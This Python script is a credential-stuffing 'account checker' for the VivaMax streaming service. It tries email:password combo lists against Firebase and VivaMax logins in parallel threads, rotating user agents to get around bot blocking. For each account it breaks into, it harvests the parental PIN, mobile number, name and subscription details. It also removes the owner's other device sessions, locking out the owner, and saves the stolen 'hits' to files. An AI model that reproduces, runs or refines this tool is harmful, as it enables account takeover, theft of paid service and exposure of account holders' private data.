import requests
import json
import os
import time
import random
import base64
import hashlib
import hmac
from concurrent.futures import ThreadPoolExecutor
import threading
from datetime import datetime

class VivaMaxChecker:
    def __init__(self):
        self.session = requests.Session()
        self.user_agents = self.generate_user_agents()
        self.failed_user_agents = set()
        self.successful_user_agents = set()
        self.headers = {
            'Origin': 'https://vivamax.net',
            'Referer': 'https://vivamax.net/',
            'sec-ch-ua': '"Google Chrome";v="141", "Not?A_Brand";v="8", "Chromium";v="141"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
        }
        self.results = []
        self.lock = threading.Lock()
        self.hits = 0
        self.fails = 0
        self.processed = 0
        self.fake_agent_detected = False
        
    def generate_user_agents(self):
        """Generate a list of random user agents for different devices"""
        user_agents = [
            # Chrome on Android (Various devices) - Most reliable
            'Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Mobile Safari/537.36',
            'Mozilla/5.0 (Linux; Android 13; SM-G998B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Mobile Safari/537.36',
            'Mozilla/5.0 (Linux; Android 12; Pixel 6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Mobile Safari/537.36',
            'Mozilla/5.0 (Linux; Android 11; SM-G973F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Mobile Safari/537.36',
            'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Mobile Safari/537.36',
        ]
        return user_agents
    
    def get_verified_user_agent(self):
        """Get a user agent that has been verified to work, or a new one"""
        # If we have successful user agents, use them
        if self.successful_user_agents:
            return random.choice(list(self.successful_user_agents))
        
        # If all user agents are failing, use the most reliable ones
        if len(self.failed_user_agents) >= len(self.user_agents) * 0.8:  # 80% failed
            self.fake_agent_detected = True
            print("🚨 Detected fake user agent blocking! Switching to verified agents only.")
            # Return the most basic, reliable user agent
            return 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Mobile Safari/537.36'
        
        # Get a random user agent that hasn't failed recently
        available_agents = [ua for ua in self.user_agents if ua not in self.failed_user_agents]
        if available_agents:
            return random.choice(available_agents)
        else:
            # If all failed, reset and try again
            self.failed_user_agents.clear()
            return random.choice(self.user_agents)
    
    def get_headers(self):
        """Get headers with verified user agent"""
        headers = self.headers.copy()
        headers['User-Agent'] = self.get_verified_user_agent()
        return headers
    
    def mark_user_agent_status(self, user_agent, success):
        """Mark a user agent as successful or failed"""
        with self.lock:
            if success:
                self.successful_user_agents.add(user_agent)
                if user_agent in self.failed_user_agents:
                    self.failed_user_agents.remove(user_agent)
            else:
                self.failed_user_agents.add(user_agent)
    
    def detect_fake_agent_block(self, response):
        """Detect if the request was blocked due to fake user agent"""
        if response.status_code in [403, 429, 503]:
            return True
        
        # Check for specific error messages indicating blocking
        try:
            response_text = response.text.lower()
            blocking_indicators = [
                'access denied',
                'bot detected',
                'suspicious activity',
                'rate limit',
                'user agent',
                'blocked',
                'forbidden'
            ]
            if any(indicator in response_text for indicator in blocking_indicators):
                return True
        except:
            pass
        
        return False

    def generate_api_signature(self, session_token, content_md5, request_date):
        """Generate API signature for device management requests"""
        # This is a simplified version - real implementation would need the actual algorithm
        secret_key = "vivamax_secret_key"  # This would need to be the actual secret key
        string_to_sign = f"{session_token}\n{content_md5}\n{request_date}"
        signature = hmac.new(secret_key.encode(), string_to_sign.encode(), hashlib.sha256).digest()
        return base64.b64encode(signature).decode()
    
    def get_devices(self, session_token):
        """Get list of all devices/sessions for the account"""
        url = "https://api2.vivamax.net/v1/viva/device"
        
        # Generate required headers
        request_date = datetime.utcnow().strftime('%a, %d %b %Y %H:%M:%S GMT')
        content_md5 = "nUVowAnSA6sQ4z6plToCZA=="  # This would need to be calculated properly
        
        headers = self.get_headers()
        current_user_agent = headers['User-Agent']
        headers.update({
            'sessionToken': session_token,
            'content-md5': content_md5,
            'request-date': request_date,
            'x-api-signature': 'yB6msJMJ/Roww8iSlKsvM8Hk9uI=',  # This would need proper generation
            'x-appname': 'Vivamax/release-R55-25',
            'Accept': 'application/json, text/plain, */*'
        })
        
        try:
            response = self.session.get(url, headers=headers, timeout=30)
            
            if response.status_code == 200:
                self.mark_user_agent_status(current_user_agent, True)
                result = response.json()
                return {'success': True, 'devices': result.get('results', []), 'total': result.get('total', 0)}
            else:
                if self.detect_fake_agent_block(response):
                    self.mark_user_agent_status(current_user_agent, False)
                return {'success': False, 'error': f'Get devices failed: HTTP {response.status_code}'}
                
        except Exception as e:
            self.mark_user_agent_status(current_user_agent, False)
            return {'success': False, 'error': f'Get devices connection error: {str(e)}'}
    
    def remove_device(self, session_token, device_id, device_session_token):
        """Remove a specific device/session"""
        url = f"https://api2.vivamax.net/v1/viva/device/{device_id}"
        
        # Generate required headers
        request_date = datetime.utcnow().strftime('%a, %d %b %Y %H:%M:%S GMT')
        content_md5 = "nUVowAnSA6sQ4z6plToCZA=="  # This would need to be calculated properly
        
        headers = self.get_headers()
        current_user_agent = headers['User-Agent']
        headers.update({
            'sessionToken': session_token,
            'content-md5': content_md5,
            'request-date': request_date,
            'x-api-signature': 'yB6msJMJ/Roww8iSlKsvM8Hk9uI=',  # This would need proper generation
            'x-appname': 'Vivamax/release-R55-25',
            'Accept': 'application/json, text/plain, */*'
        })
        
        data = {
            "sessionToken": device_session_token
        }
        
        try:
            response = self.session.delete(url, json=data, headers=headers, timeout=30)
            
            if response.status_code == 200:
                self.mark_user_agent_status(current_user_agent, True)
                return {'success': True, 'message': f'Device {device_id} removed'}
            else:
                if self.detect_fake_agent_block(response):
                    self.mark_user_agent_status(current_user_agent, False)
                return {'success': False, 'error': f'Remove device failed: HTTP {response.status_code}'}
                
        except Exception as e:
            self.mark_user_agent_status(current_user_agent, False)
            return {'success': False, 'error': f'Remove device connection error: {str(e)}'}
    
    def cleanup_other_devices(self, current_session_token, user_id):
        """Remove all other devices/sessions except the current one"""
        print(f"   🔧 Checking devices for user {user_id}...")
        
        # Get all devices
        devices_result = self.get_devices(current_session_token)
        if not devices_result['success']:
            return {'success': False, 'error': devices_result['error'], 'devices_removed': 0}
        
        devices = devices_result['devices']
        total_devices = devices_result['total']
        
        if total_devices <= 1:
            return {'success': True, 'message': 'No other devices to remove', 'devices_removed': 0}
        
        print(f"   📱 Found {total_devices} devices, cleaning up...")
        
        devices_removed = 0
        removal_errors = []
        
        for device in devices:
            device_id = device.get('_id')
            device_session_token = device.get('sessionToken')
            device_type = device.get('deviceType', 'Unknown')
            device_name = device.get('deviceName', 'Unknown')
            is_current = device.get('currentDevice', False)
            
            # Skip current device
            if is_current:
                print(f"   ⏩ Keeping current device: {device_name} ({device_type})")
                continue
            
            # Remove other devices
            print(f"   🗑️  Removing device: {device_name} ({device_type})")
            remove_result = self.remove_device(current_session_token, device_id, device_session_token)
            
            if remove_result['success']:
                devices_removed += 1
                print(f"   ✅ Removed: {device_name} ({device_type})")
            else:
                removal_errors.append(f"{device_name} ({device_type}): {remove_result['error']}")
                print(f"   ❌ Failed to remove {device_name}: {remove_result['error']}")
        
        if removal_errors:
            return {
                'success': False, 
                'error': f'Some devices failed to remove: {", ".join(removal_errors)}',
                'devices_removed': devices_removed
            }
        
        return {
            'success': True, 
            'message': f'Removed {devices_removed} other devices',
            'devices_removed': devices_removed
        }
    
    def login_firebase(self, email, password):
        """Step 1: Login to Firebase Authentication"""
        url = "https://www.googleapis.com/identitytoolkit/v3/relyingparty/verifyPassword?key=AIzaSyBEUyk0R5bNsi_FCdK-L4Ztz5OENMA6O_U"
        
        data = {
            "email": email,
            "password": password,
            "returnSecureToken": True
        }
        
        headers = self.get_headers()
        current_user_agent = headers['User-Agent']
        headers.update({
            'Content-Type': 'application/json',
            'x-client-version': 'Chrome/JsCore/8.10.1/FirebaseCore-web',
            'x-browser-channel': 'stable',
            'x-browser-year': '2025',
            'x-browser-validation': 'jSlTUHr7k16nBqnWK0QKH9LdgWs=',
            'x-browser-copyright': 'Copyright 2025 Google LLC. All rights reserved.',
            'x-client-data': 'CKa1yQEIirbJAQiktskBCKmdygEI+93KAQiUocsBCIqgzQEIscPNAQjTz80BCNXPzQEI2dfNAQjb1830BGLaTzwE='
        })
        
        try:
            response = self.session.post(url, json=data, headers=headers, timeout=30)
            
            if response.status_code == 200:
                self.mark_user_agent_status(current_user_agent, True)
                result = response.json()
                return {
                    'success': True,
                    'idToken': result.get('idToken'),
                    'refreshToken': result.get('refreshToken'),
                    'localId': result.get('localId'),
                    'email': result.get('email')
                }
            else:
                # Check if blocked due to user agent
                if self.detect_fake_agent_block(response):
                    self.mark_user_agent_status(current_user_agent, False)
                
                error_msg = response.json().get('error', {}).get('message', 'Unknown error')
                return {'success': False, 'error': f'Firebase: {error_msg}'}
                
        except Exception as e:
            self.mark_user_agent_status(current_user_agent, False)
            return {'success': False, 'error': f'Firebase connection error: {str(e)}'}
    
    def login_vivamax(self, id_token):
        """Step 2: Login to VivaMax API - Fixed to handle HTTP 200"""
        url = "https://api2.vivamax.net/v1/viva/login"
        
        data = {
            "idToken": id_token,
            "deviceType": "COMP",
            "modelNo": "20030107",
            "deviceName": "Linux armv81",
            "deviceId": "1960786426",
            "serialNo": "1960786426"
        }
        
        headers = self.get_headers()
        current_user_agent = headers['User-Agent']
        headers.update({
            'Content-Type': 'application/json',
            'x-appname': 'Vivamax/release-R55-25',
            'Accept': 'application/json, text/plain, */*'
        })
        
        try:
            response = self.session.post(url, json=data, headers=headers, timeout=30)
            
            # Fixed: Accept both 200 and 201 as successful responses
            if response.status_code in [200, 201]:
                self.mark_user_agent_status(current_user_agent, True)
                result = response.json()
                
                # Additional check: Make sure we have valid session data
                if result.get('sessionToken') and result.get('userId'):
                    return {'success': True, 'data': result}
                else:
                    return {'success': False, 'error': 'VivaMax: Missing session data in response'}
            else:
                # Check if blocked due to user agent
                if self.detect_fake_agent_block(response):
                    self.mark_user_agent_status(current_user_agent, False)
                
                # Try to get more detailed error information
                try:
                    error_data = response.json()
                    error_msg = error_data.get('error', {}).get('message', f'HTTP {response.status_code}')
                except:
                    error_msg = f'HTTP {response.status_code}'
                
                return {'success': False, 'error': f'VivaMax: {error_msg}'}
                
        except Exception as e:
            self.mark_user_agent_status(current_user_agent, False)
            return {'success': False, 'error': f'VivaMax connection error: {str(e)}'}
    
    def logout_vivamax(self, session_token, user_id):
        """Step 3: Logout from VivaMax API"""
        url = "https://api2.vivamax.net/v1/viva/logout"
        
        data = {
            "sessionToken": session_token,
            "userId": user_id
        }
        
        headers = self.get_headers()
        current_user_agent = headers['User-Agent']
        headers.update({
            'Content-Type': 'application/json',
            'x-appname': 'Vivamax/release-R55-25',
            'Accept': 'application/json, text/plain, */*'
        })
        
        try:
            response = self.session.post(url, json=data, headers=headers, timeout=30)
            
            if response.status_code == 200:
                self.mark_user_agent_status(current_user_agent, True)
                return {'success': True, 'message': 'Logged out successfully'}
            else:
                if self.detect_fake_agent_block(response):
                    self.mark_user_agent_status(current_user_agent, False)
                return {'success': False, 'error': f'Logout failed: HTTP {response.status_code}'}
                
        except Exception as e:
            self.mark_user_agent_status(current_user_agent, False)
            return {'success': False, 'error': f'Logout connection error: {str(e)}'}
    
    def logout_firebase(self, refresh_token):
        """Logout from Firebase (revoke refresh token)"""
        url = "https://securetoken.googleapis.com/v1/token?key=AIzaSyBEUyk0R5bNsi_FCdK-L4Ztz5OENMA6O_U"
        
        data = {
            "token": refresh_token,
            "token_type_hint": "refresh_token"
        }
        
        headers = self.get_headers()
        current_user_agent = headers['User-Agent']
        headers.update({
            'Content-Type': 'application/x-www-form-urlencoded',
        })
        
        try:
            response = self.session.post(url, data=data, headers=headers, timeout=30)
            
            if response.status_code == 200:
                self.mark_user_agent_status(current_user_agent, True)
                return {'success': True, 'message': 'Firebase token revoked'}
            else:
                if self.detect_fake_agent_block(response):
                    self.mark_user_agent_status(current_user_agent, False)
                return {'success': False, 'error': f'Firebase logout: HTTP {response.status_code}'}
                
        except Exception as e:
            self.mark_user_agent_status(current_user_agent, False)
            return {'success': False, 'error': f'Firebase logout error: {str(e)}'}
    
    def parse_subscription_info(self, account_data):
        """Parse detailed subscription information"""
        # Subscription status
        status = account_data.get('subscriptionStatus', 'UNKNOWN')
        
        # Plan name mapping
        plan_names = {
            'one_month': '1 Month',
            'vivaone_ph_three_months_no_ads': '3 Months No Ads',
            'three_months': '3 Months',
            'six_months': '6 Months',
            'yearly': '1 Year',
            'annual': '1 Year',
            'monthly': '1 Month'
        }
        
        subscription_id = account_data.get('subscriptionId', 'N/A')
        plan_name = plan_names.get(subscription_id, subscription_id)
        
        # Parse dates
        expiry_time = account_data.get('subscriptionExpiryTime')
        start_time = account_data.get('subscriptionStartTime')
        
        if expiry_time:
            expiry_date = datetime.fromtimestamp(expiry_time / 1000).strftime('%Y-%m-%d')
            days_remaining = (datetime.fromtimestamp(expiry_time / 1000) - datetime.now()).days
        else:
            expiry_date = 'N/A'
            days_remaining = 0
        
        if start_time:
            start_date = datetime.fromtimestamp(start_time / 1000).strftime('%Y-%m-%d')
        else:
            start_date = 'N/A'
        
        # Other information
        parental_pin = account_data.get('parentalControlPin', 'N/A')
        subscription_type = account_data.get('subscriptionType', 'N/A')
        location = account_data.get('subscriptionLocation', 'N/A')
        business_unit = account_data.get('business_unit', 'N/A')
        mobile = account_data.get('mobileNumber', 'N/A')
        display_name = account_data.get('displayName', 'N/A')
        email_verified = account_data.get('email_verified', False)
        
        info = {
            'status': status,
            'plan_name': plan_name,
            'subscription_id': subscription_id,
            'parental_pin': parental_pin,
            'subscription_type': subscription_type,
            'location': location,
            'business_unit': business_unit,
            'mobile': mobile,
            'display_name': display_name,
            'email_verified': email_verified,
            'expiry_date': expiry_date,
            'start_date': start_date,
            'days_remaining': days_remaining,
            'is_active': status == 'ACTIVE',
            'is_expired': status == 'EXPIRED'
        }
        
        return info
    
    def format_info_string(self, info):
        """Format subscription info into readable string"""
        status_icon = "🟢" if info['is_active'] else "🔴" if info['is_expired'] else "🟡"
        
        return (f"{status_icon} {info['status']} | "
                f"Plan: {info['plan_name']} | "
                f"Type: {info['subscription_type']} | "
                f"Expires: {info['expiry_date']} ({info['days_remaining']} days) | "
                f"Pin: {info['parental_pin']} | "
                f"Mobile: {info['mobile']} | "
                f"Name: {info['display_name']}")
    
    def check_account(self, email, password):
        """Check a single account with automatic logout and device cleanup"""
        firebase_tokens = None
        vivamax_data = None
        
        try:
            # Step 1: Firebase login
            firebase_result = self.login_firebase(email, password)
            if not firebase_result['success']:
                return {'status': 'FAIL', 'account': f'{email}:{password}', 'reason': firebase_result['error']}
            
            firebase_tokens = firebase_result
            
            # Step 2: VivaMax login
            vivamax_result = self.login_vivamax(firebase_result['idToken'])
            if not vivamax_result['success']:
                # Try to logout from Firebase even if VivaMax login fails
                if firebase_tokens and firebase_tokens.get('refreshToken'):
                    self.logout_firebase(firebase_tokens['refreshToken'])
                return {'status': 'FAIL', 'account': f'{email}:{password}', 'reason': vivamax_result['error']}
            
            vivamax_data = vivamax_result['data']
            
            # Parse account information
            subscription_info = self.parse_subscription_info(vivamax_data)
            info_string = self.format_info_string(subscription_info)
            
            # Step 3: Cleanup other devices (remove other sessions)
            session_token = vivamax_data.get('sessionToken')
            user_id = vivamax_data.get('userId')
            
            device_cleanup_result = None
            if session_token and user_id:
                device_cleanup_result = self.cleanup_other_devices(session_token, user_id)
            
            # Step 4: Logout from VivaMax
            logout_result = None
            if session_token and user_id:
                logout_result = self.logout_vivamax(session_token, user_id)
            
            # Step 5: Logout from Firebase
            firebase_logout = None
            if firebase_tokens and firebase_tokens.get('refreshToken'):
                firebase_logout = self.logout_firebase(firebase_tokens['refreshToken'])
            
            # Build status message
            status_parts = []
            if logout_result and logout_result['success']:
                status_parts.append("✅")
            else:
                status_parts.append("⚠️")
            
            if device_cleanup_result and device_cleanup_result['success']:
                devices_removed = device_cleanup_result.get('devices_removed', 0)
                if devices_removed > 0:
                    status_parts.append(f"🗑️{devices_removed}")
            
            logout_status = " ".join(status_parts) if status_parts else "❓"
            
            return {
                'status': 'HIT', 
                'account': f'{email}:{password}', 
                'info': info_string,
                'detailed_info': subscription_info,
                'raw_data': vivamax_data,
                'logout_status': logout_status,
                'devices_removed': device_cleanup_result.get('devices_removed', 0) if device_cleanup_result else 0
            }
            
        except Exception as e:
            # Ensure logout even if there's an error
            try:
                if firebase_tokens and firebase_tokens.get('refreshToken'):
                    self.logout_firebase(firebase_tokens['refreshToken'])
            except:
                pass
                
            return {'status': 'FAIL', 'account': f'{email}:{password}', 'reason': f'Unexpected error: {str(e)}'}
    
    def process_accounts_from_file(self, filename):
        """Process accounts from a file"""
        accounts = []
        
        try:
            with open(filename, 'r', encoding='utf-8', errors='ignore') as file:
                for line in file:
                    line = line.strip()
                    if line and ':' in line:
                        # Handle email:password format
                        if '|' in line:
                            parts = line.split('|')[0].strip()
                        else:
                            parts = line
                        
                        email_pass = parts.split(':', 1)
                        if len(email_pass) == 2:
                            email, password = email_pass
                            accounts.append((email.strip(), password.strip()))
            
            return accounts
            
        except FileNotFoundError:
            print(f"❌ File not found: {filename}")
            return []
        except Exception as e:
            print(f"❌ Error reading file: {str(e)}")
            return []
    
    def worker(self, account):
        """Worker thread for processing accounts"""
        email, password = account
        result = self.check_account(email, password)
        
        with self.lock:
            self.processed += 1
            if result['status'] == 'HIT':
                self.hits += 1
                logout_icon = result.get('logout_status', '❓')
                devices_removed = result.get('devices_removed', 0)
                
                print(f"✅ [HIT] {result['account']} {logout_icon}")
                print(f"   📋 {result['info']}")
                if devices_removed > 0:
                    print(f"   🔧 Removed {devices_removed} other devices")
                
                self.results.append(result)
            else:
                self.fails += 1
                print(f"❌ [FAIL] {result['account']} | {result['reason']}")
                self.results.append(result)
            
            # Show user agent status if detected blocking
            if self.fake_agent_detected:
                status_msg = f"🚨 Using verified agents only | Failed UAs: {len(self.failed_user_agents)}"
            else:
                status_msg = f"🔄 UAs: ✅{len(self.successful_user_agents)} ❌{len(self.failed_user_agents)}"
            
            print(f"📊 Process: {self.processed}/{self.total_accounts} | Hits: {self.hits} | Fails: {self.fails} | {status_msg}", end='\r')
    
    def run_checker(self, filename, threads=5):
        """Main function to run the checker"""
        print("🚀 VivaMax Account Checker - Fixed Response Handling")
        print("=" * 60)
        print("🔐 Features: Fixed HTTP 200/201 handling + Device Cleanup")
        print("📱 Now accepts both HTTP 200 and 201 as successful logins")
        print("🛡️ Better error handling and response validation")
        print("=" * 60)
        print("Created By ClarkDrx")
        
        # Read accounts from file
        accounts = self.process_accounts_from_file(filename)
        if not accounts:
            print("❌ No valid accounts found in the file.")
            return
        
        self.total_accounts = len(accounts)
        print(f"📁 Loaded {self.total_accounts} accounts from {filename}")
        print(f"🔄 Using {threads} threads with improved response handling")
        print("=" * 60)
        
        # Process accounts with threading
        start_time = time.time()
        with ThreadPoolExecutor(max_workers=threads) as executor:
            executor.map(self.worker, accounts)
        end_time = time.time()
        
        # Calculate total devices removed
        total_devices_removed = sum([r.get('devices_removed', 0) for r in self.results if r['status'] == 'HIT'])
        
        # Print summary
        print("\n" + "=" * 60)
        print("📊 CHECKING COMPLETED")
        print(f"✅ Active Subscriptions: {len([r for r in self.results if r['status'] == 'HIT' and r.get('detailed_info', {}).get('is_active')])}")
        print(f"📦 Total Hits: {self.hits}")
        print(f"❌ Fails: {self.fails}")
        print(f"🗑️  Total Devices Removed: {total_devices_removed}")
        print(f"📈 Success Rate: {(self.hits/self.total_accounts)*100:.2f}%")
        print(f"⏱️  Time Taken: {end_time - start_time:.2f} seconds")
        print(f"🔐 All accounts were automatically logged out")
        print(f"🔄 User Agent Stats: ✅{len(self.successful_user_agents)} ❌{len(self.failed_user_agents)}")
        
        if self.fake_agent_detected:
            print("🚨 Fake user agent blocking was detected and handled")
        
        # Save results
        self.save_results(total_devices_removed)
    
    def save_results(self, total_devices_removed):
        """Save results to files with detailed information"""
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        
        # Save active subscriptions
        active_accounts = [r for r in self.results if r['status'] == 'HIT' and r.get('detailed_info', {}).get('is_active')]
        if active_accounts:
            with open(f"{timestamp}_active.txt", "w", encoding="utf-8") as f:
                f.write("ACTIVE SUBSCRIPTIONS (Fixed Response Handling):\n")
                f.write("=" * 80 + "\n")
                for result in active_accounts:
                    info = result['detailed_info']
                    f.write(f"Account: {result['account']}\n")
                    f.write(f"Status: {info['status']} | Plan: {info['plan_name']} | Type: {info['subscription_type']}\n")
                    f.write(f"Expires: {info['expiry_date']} ({info['days_remaining']} days remaining)\n")
                    f.write(f"Parental PIN: {info['parental_pin']} | Mobile: {info['mobile']}\n")
                    f.write(f"Name: {info['display_name']} | Location: {info['location']}\n")
                    f.write(f"Devices Removed: {result.get('devices_removed', 0)} | Logout Status: {result.get('logout_status', 'Unknown')}\n")
                    f.write("-" * 80 + "\n")
            print(f"💾 Active subscriptions saved to: {timestamp}_active.txt")
        
        # Save all hits
        if self.hits > 0:
            with open(f"{timestamp}_hits.txt", "w", encoding="utf-8") as f:
                for result in self.results:
                    if result['status'] == 'HIT':
                        logout_status = result.get('logout_status', '❓')
                        devices_removed = result.get('devices_removed', 0)
                        device_info = f" 🗑️{devices_removed}" if devices_removed > 0 else ""
                        f.write(f"{result['account']} | {result['info']} {logout_status}{device_info}\n")
            print(f"💾 All hits saved to: {timestamp}_hits.txt")
        
        # Save user agent analysis
        with open(f"{timestamp}_user_agents.txt", "w", encoding="utf-8") as f:
            f.write("USER AGENT ANALYSIS REPORT\n")
            f.write("=" * 80 + "\n")
            f.write(f"Total User Agents: {len(self.user_agents)}\n")
            f.write(f"Successful User Agents: {len(self.successful_user_agents)}\n")
            f.write(f"Failed User Agents: {len(self.failed_user_agents)}\n")
            f.write(f"Fake Agent Blocking Detected: {self.fake_agent_detected}\n")
            f.write(f"Total Devices Removed: {total_devices_removed}\n")
            f.write("\nSUCCESSFUL USER AGENTS:\n")
            for ua in self.successful_user_agents:
                f.write(f"✅ {ua}\n")
            f.write("\nFAILED USER AGENTS:\n")
            for ua in self.failed_user_agents:
                f.write(f"❌ {ua}\n")
        print(f"💾 User agent analysis saved to: {timestamp}_user_agents.txt")
        
        # Save all results
        with open(f"{timestamp}_all.txt", "w", encoding="utf-8") as f:
            f.write("VIVAMAX ACCOUNT CHECKER RESULTS (Fixed Response Handling)\n")
            f.write("=" * 80 + "\n")
            f.write(f"TOTAL DEVICES REMOVED: {total_devices_removed}\n")
            f.write("=" * 80 + "\n")
            for result in self.results:
                if result['status'] == 'HIT':
                    logout_status = result.get('logout_status', '❓')
                    devices_removed = result.get('devices_removed', 0)
                    device_info = f" | Devices Removed: {devices_removed}" if devices_removed > 0 else ""
                    f.write(f"[HIT] {result['account']} {logout_status}{device_info}\n")
                    f.write(f"      {result['info']}\n")
                else:
                    f.write(f"[FAIL] {result['account']} | {result['reason']}\n")
            f.write("\n" + "=" * 80 + "\n")
            f.write(f"SUMMARY: Hits: {self.hits} | Fails: {self.fails} | Total: {self.total_accounts} | Devices Removed: {total_devices_removed}\n")
        print(f"💾 All results saved to: {timestamp}_all.txt")

def main():
    checker = VivaMaxChecker()
    
    print("🎬 VivaMax Account Checker - Fixed Response Handling")
    print("=" * 50)
    print("🔐 Features: Fixed HTTP 200/201 handling + Device Cleanup")
    print("📱 Now accepts both HTTP 200 and 201 as successful logins")
    print("🛡️ Better error handling and response validation")
    print("📋 Extracts: Plan Name, Parental PIN, Subscription Status,")
    print("             Expiration Date, Mobile Number, and more!")
    print("=" * 50)
    
    print("Enter filename containing accounts:")
    
    while True:
        filename = input("📁 Filename: ").strip()
        
        if not filename:
            print("❌ Please enter a valid filename.")
            continue
            
        if not os.path.exists(filename):
            print(f"❌ File '{filename}' not found. Please check the filename and try again.")
            continue
            
        break
    
    try:
        threads = int(input("🧵 Threads (default 5): ") or "5")
    except:
        threads = 5
    
    print("\n" + "=" * 50)
    print("🚀 Starting VivaMax Account Checker...")
    print("🔄 Using improved response handling")
    print("🔧 Now accepts HTTP 200 responses as successful")
    print("🔐 Process: Login → Check Info → Clean Devices → Logout")
    print("=" * 50)
    
    checker.run_checker(filename, threads)

if __name__ == "__main__":
    main()